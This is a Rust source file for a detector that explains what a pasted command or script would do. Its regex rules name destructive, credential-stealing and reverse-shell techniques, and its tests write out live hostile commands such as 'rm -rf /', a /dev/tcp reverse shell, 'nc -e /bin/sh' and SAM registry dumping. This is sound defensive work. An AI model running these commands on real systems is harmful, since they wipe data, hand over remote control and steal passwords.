// What would this command do?
//
// Works on one command someone was told to paste, or on a whole script. Rules
// describe behaviour ("deletes the backups") rather than exact malware, so a
// new script doing an old trick is still caught.
//
// Commands are often disguised, so each is read several ways: as written, with
// filler characters removed (p^ow^ersh^ell is powershell to Windows), and with
// any base64 decoded. Decoded text goes through the same steps again.
//
// Reading text can never catch everything: a script can build its commands
// while running. A clean result means "nothing recognised", not "safe".

use crate::inspect::Finding;
use crate::processes::monitor::Severity;
use regex::Regex;
use std::sync::OnceLock;

const MAX_LAYERS:u32 = 4;
// a script bigger than this is read only this far
pub const MAX_BYTES:u64 = 4 * 1024 * 1024;

struct Rule {
    severity:Severity,
    pattern:&'static str,
    title:&'static str,
    detail:&'static str,
}

use Severity::{Critical,Warning};

// matched against lower-case text with runs of spaces squeezed to one
const RULES:&[Rule] = &[
    // ---- damage
    Rule {
        severity: Critical,
        pattern: r"\brm (-[-\w]+ )*-[-\w]*[rf][-\w]* (-[-\w]+ )*(/|~|\$home|/\*|~/\*)(\s|;|&|\||$)|--no-preserve-root",
        title: "Deletes everything",
        detail: "It removes your whole home folder or the entire system, without asking.",
    },
    Rule {
        severity: Critical,
        pattern: r"\b(rd|rmdir|del|erase)\b[^&|\n]* /s[^&|\n]* (c:\\?|%systemdrive%\\?|%userprofile%|c:\\(windows|users)\\?)(\*(\.\*)?)?(\s|&|\||$)|remove-item[^;|\n]*-recurse[^;|\n]* (c:\\|\$home|\$env:userprofile)(\*)?(\s|;|$)|\bformat(\.com)? [c-z]: ",
        title: "Deletes everything",
        detail: "It wipes a drive, Windows, or your user folder.",
    },
    Rule {
        severity: Critical,
        pattern: r"\bdd\b[^|;\n]* of=/dev/(sd|nvme|hd|vd|mmcblk|disk)|\bmkfs(\.\w+)? [^;\n]*/dev/|> ?/dev/(sd|nvme|hd|vd|mmcblk)",
        title: "Overwrites a disk",
        detail: "It writes straight onto a drive, which destroys everything on it.",
    },
    Rule {
        severity: Critical,
        pattern: r":\(\) ?\{ ?:\|: ?& ?\} ?;|%0 ?\| ?%0",
        title: "Fork bomb",
        detail: "It starts copies of itself until the computer freezes.",
    },
    Rule {
        severity: Critical,
        pattern: r"vssadmin(\.exe)? [^\n]*(delete|resize) shadow|shadowcopy [^\n]*delete|wbadmin(\.exe)? delete|bcdedit(\.exe)? [^\n]*recoveryenabled no|win32_shadowcopy[^\n]*(delete|remove)",
        title: "Deletes your backups",
        detail: "It removes the restore points Windows keeps. Ransomware does this first, so that you cannot get your files back.",
    },
    // ---- hiding from protection
    Rule {
        severity: Critical,
        pattern: r"set-mppreference [^\n]*-(disable\w+ (\$true|1)|exclusion\w+)|add-mppreference [^\n]*-exclusion|disableantispyware|\b(sc|net)(\.exe)? (stop|delete|config) (windefend|wscsvc|sense)|setenforce 0|netsh advfirewall [^\n]*state off|amsiutils|amsiinitfailed|amsiscanbuffer",
        title: "Switches off your protection",
        detail: "It turns off the antivirus or firewall, or tells it to ignore a folder. Nothing honest needs that.",
    },
    // ---- remote control
    Rule {
        severity: Critical,
        pattern: r"/dev/(tcp|udp)/|\b(nc|ncat|netcat)(\.exe)? [^\n|;]*(-\w*e\w* |--exec|-c )|mkfifo [^\n]*\b(nc|ncat|netcat|openssl)\b|socket\.socket[^\n]*[\s\S]{0,400}(dup2|subprocess|pty\.spawn)|net\.sockets\.tcpclient[\s\S]{0,800}(iex|invoke-expression|getstream)",
        title: "Gives someone remote control",
        detail: "It connects to another computer and hands it a command line on yours. This is called a reverse shell.",
    },
    // ---- stealing
    Rule {
        severity: Critical,
        pattern: r"mimikatz|sekurlsa|comsvcs(\.dll)?[^\n]*minidump|procdump[^\n]*lsass|reg(\.exe)? save hklm\\(sam|security|system)|ntds\.dit",
        title: "Steals passwords",
        detail: "It copies the place where Windows keeps passwords.",
    },
    Rule {
        severity: Critical,
        pattern: r"(login data|cookies\.sqlite|logins\.json|key4\.db|wallet\.dat|\.ssh/id_|\.aws/credentials)[\s\S]{0,400}(https?://|\bcurl\b|\bnc\b|invoke-webrequest|requests\.post)",
        title: "Sends your private data away",
        detail: "It reads saved logins, keys or wallets, and also talks to another computer.",
    },
    // ---- running things from the internet
    Rule {
        severity: Critical,
        pattern: r"\b(mshta|regsvr32|rundll32|msiexec|installutil|wmic)(\.exe)? [^\n&|]*(https?:|\\\\\w[^\\\n]*\\|javascript:|vbscript:)",
        title: "Uses a Windows tool to run something from the internet",
        detail: "These are real Windows programs, used here to slip past security checks. Fake \"prove you are human\" pages ask people to paste commands like this one.",
    },
    Rule {
        severity: Warning,
        pattern: r"\b(curl|wget|fetch)\b[^\n;]*\| ?(sudo )?(-\w+ )*(env )?(/\w+)*/?(ba|z|da|k)?sh\b|\b(ba|z)?sh (-c )?.?(<\(|\$\()(curl|wget)|\b(curl|wget)\b[^\n;]*\| ?(sudo )?(python|perl|ruby|node)\d?",
        title: "Downloads something and runs it at once",
        detail: "You never get to see what it runs. Some real installers work this way, so what matters is whether you trust the address.",
    },
    Rule {
        severity: Warning,
        pattern: r"(\biex\b|invoke-expression)[\s\S]{0,200}(downloadstring|invoke-webrequest|invoke-restmethod|\biwr\b|\birm\b|webclient)|(downloadstring|invoke-webrequest|invoke-restmethod|\biwr\b|\birm\b)[^\n]*\| ?(iex\b|invoke-expression)|(downloadfile|-outfile|start-bitstransfer)[\s\S]{0,300}(start-process|invoke-item|& )",
        title: "Downloads something and runs it at once",
        detail: "You never get to see what it runs. Some real installers work this way, so what matters is whether you trust the address.",
    },
    Rule {
        severity: Warning,
        pattern: r"\bcertutil(\.exe)? [^\n]*(-|/)(urlcache|decode)|\bbitsadmin(\.exe)? [^\n]*/transfer",
        title: "Downloads or unpacks a file in an unusual way",
        detail: "These tools were not made for downloading. Attackers use them because they are on every Windows computer.",
    },
    // ---- staying
    Rule {
        severity: Warning,
        pattern: r"currentversion\\run|\bschtasks(\.exe)? [^\n]*/create|register-scheduledtask|start menu\\programs\\startup|\bcrontab\b|/etc/cron|authorized_keys|launchagents|systemctl (--user )?enable|>> ?(~|\$home)/\.(bashrc|zshrc|profile|bash_profile)",
        title: "Sets itself up to keep running",
        detail: "It arranges to start again later or every time you log in. Installers do this too, so check it is one you meant to run.",
    },
    // ---- hiding from you
    Rule {
        severity: Warning,
        pattern: r"(powershell|pwsh)[^\n]*-(w|win|window|windowstyle) (hidden|1)\b|(powershell|pwsh)[^\n]*-(ep|ex\w*) (bypass|unrestricted)|chattr \+i|attrib(\.exe)? [^\n]*\+h",
        title: "Tries not to be noticed",
        detail: "It hides its window or files, or skips the check on which scripts may run.",
    },
];

fn rules() -> &'static Vec<(Regex,&'static Rule)> {
    static COMPILED:OnceLock<Vec<(Regex,&'static Rule)>> = OnceLock::new();
    COMPILED.get_or_init(|| RULES.iter().map(|rule| (Regex::new(rule.pattern).expect("rule pattern"),rule)).collect())
}

fn squeeze(text:&str) -> String {
    let mut out = String::with_capacity(text.len());
    for character in text.to_lowercase().chars() {
        let character = if character == '\t' || character == '\r' { ' ' } else { character };
        if !(character == ' ' && out.ends_with(' ')) {
            out.push(character);
        }
    }
    out
}

// Characters a shell throws away, which split words up to hide them: carets
// (cmd), backticks (PowerShell), quotes in the middle of a word, "+" joining
// two strings, and a line ending in a backslash.
fn without_filler(text:&str) -> String {
    static JOIN:OnceLock<Regex> = OnceLock::new();
    let join = JOIN.get_or_init(|| Regex::new(r#"['"] ?\+ ?['"]|\\\n"#).expect("join pattern"));
    join.replace_all(text,"").chars().filter(|c| !matches!(c,'^' | '`' | '"' | '\'')).collect()
}

fn decode_base64(text:&str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(text.len() * 3 / 4);
    let (mut buffer,mut bits) = (0u32,0u32);
    for byte in text.trim_end_matches('=').bytes() {
        let value = match byte {
            b'A'..=b'Z' => byte - b'A',
            b'a'..=b'z' => byte - b'a' + 26,
            b'0'..=b'9' => byte - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };
        buffer = buffer << 6 | value as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((buffer >> bits) as u8);
            buffer &= (1 << bits) - 1;
        }
    }
    Some(out)
}

// base64 that turns out to be text. PowerShell's is UTF-16.
fn hidden_text(text:&str) -> Vec<String> {
    static BASE64:OnceLock<Regex> = OnceLock::new();
    let pattern = BASE64.get_or_init(|| Regex::new(r"[A-Za-z0-9+/]{16,}={0,2}").expect("base64 pattern"));
    let readable = |s:&String| s.chars().count() >= 8 && s.chars().all(|c| c.is_ascii_graphic() || c.is_ascii_whitespace());
    pattern
        .find_iter(text)
        .filter_map(|found| {
            let bytes = decode_base64(found.as_str())?;
            let wide:Vec<u16> = bytes.chunks_exact(2).map(|pair| u16::from_le_bytes([pair[0],pair[1]])).collect();
            [String::from_utf16(&wide).ok(),String::from_utf8(bytes).ok()].into_iter().flatten().find(readable)
        })
        .collect()
}

pub fn check(text:&str) -> Vec<Finding> {
    let mut findings = Vec::new();
    check_layer(text,0,&mut findings);
    findings.sort_by(|a,b| b.severity.cmp(&a.severity));
    findings
}

fn check_layer(text:&str,layer:u32,findings:&mut Vec<Finding>) {
    let plain = squeeze(text);
    let clean = squeeze(&without_filler(text));
    for (pattern,rule) in rules() {
        if findings.iter().any(|f| f.title == rule.title) {
            continue;
        }
        let Some(hit) = pattern.find(&plain).or_else(|| pattern.find(&clean)) else { continue };
        let mut shown:String = hit.as_str().trim().chars().take(80).collect();
        if layer > 0 {
            shown = format!("hidden: {}",shown);
        }
        findings.push(Finding::new(rule.severity,rule.title,rule.detail).at(shown));
    }

    if layer >= MAX_LAYERS {
        return;
    }
    for hidden in hidden_text(text) {
        let before = findings.iter().filter(|f| f.severity >= Severity::Warning).count();
        check_layer(&hidden,layer + 1,findings);
        let harmful = findings.iter().filter(|f| f.severity >= Severity::Warning).count() > before;
        if harmful && !findings.iter().any(|f| f.title == "Hides what it does") {
            findings.push(Finding::new(
                Severity::Critical,
                "Hides what it does",
                "The risky part was scrambled (base64) so that you would not see it. Petri unscrambled it. Honest commands have no reason to do this.",
            ).at(hidden.chars().take(120).collect::<String>()));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn worst(text:&str) -> Option<Severity> {
        check(text).first().map(|f| f.severity)
    }

    fn encode(bytes:&[u8]) -> String {
        const SET:&[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        bytes.chunks(3).map(|c| {
            let n = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32;
            (0..4).map(|i| if i <= c.len() { SET[(n >> (18 - 6 * i) & 63) as usize] as char } else { '=' }).collect::<String>()
        }).collect()
    }

    #[test]
    fn dangerous_commands_are_caught() {
        for command in [
            "rm -rf /",
            "sudo rm -r -f ~/*",
            "rm -rf --no-preserve-root /",
            "rd /s /q C:\\",
            "Remove-Item -Recurse -Force C:\\",
            "dd if=/dev/zero of=/dev/sda bs=1M",
            ":(){ :|:& };:",
            "vssadmin delete shadows /all /quiet",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "nc -e /bin/sh 10.0.0.1 4444",
            "mshta https://example.com/verify.hta",
            "rundll32 \\\\example.com\\share\\a.dll,Run",
            "reg save HKLM\\SAM sam.bak",
            "m^sh^ta h^ttps://example.com/x",
            "Set-Mp`Preference -Dis`ableRealtimeMonitoring $true",
        ] {
            assert_eq!(worst(command),Some(Severity::Critical),"{}",command);
        }
    }

    #[test]
    fn risky_commands_are_warnings() {
        for command in [
            "curl -sSf https://sh.rustup.rs | sh",
            "iex (iwr https://example.com/install.ps1)",
            "irm https://example.com/i | iex",
            "powershell -w hidden -c dir",
            "certutil -urlcache -f http://example.com/a a.exe",
            "schtasks /create /tn x /tr y",
        ] {
            assert_eq!(worst(command),Some(Severity::Warning),"{}",command);
        }
    }

    #[test]
    fn everyday_commands_are_left_alone() {
        for command in [
            "ls -la","git commit -m 'remove old files'","rm -rf node_modules","rm -rf ./dist /tmp/build",
            "rm -f ~/notes.txt","cargo build --release","curl -O https://example.com/file.zip","del /q *.tmp",
            "rd /s /q C:\\project\\dist","Remove-Item -Recurse C:\\project\\dist","docker run --rm -it alpine sh",
            "python -m http.server","dd if=disk.iso of=backup.img","npm run format","msiexec /i setup.msi",
            "echo hello > /dev/null","tar czf a.tgz src | cat",
        ] {
            assert_eq!(worst(command),None,"{}: {:?}",command,check(command));
        }
    }

    #[test]
    fn encoded_commands_are_unscrambled() {
        let wide:Vec<u8> = "iex (iwr http://example.com/a)".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        let command = format!("powershell -enc {}",encode(&wide));
        let findings = check(&command);
        assert_eq!(findings[0].title,"Hides what it does","{:?}",findings);

        // twice over
        let inner = format!("echo {} | base64 -d | sh",encode(b"nc -e /bin/sh 10.0.0.1 4444"));
        let command = format!("echo {} | base64 -d | bash",encode(inner.as_bytes()));
        assert!(check(&command).iter().any(|f| f.title == "Gives someone remote control"));
        // harmless base64 is not an accusation
        assert!(check(&format!("echo {} | base64 -d",encode(b"hello there, how are you"))).is_empty());
    }
}
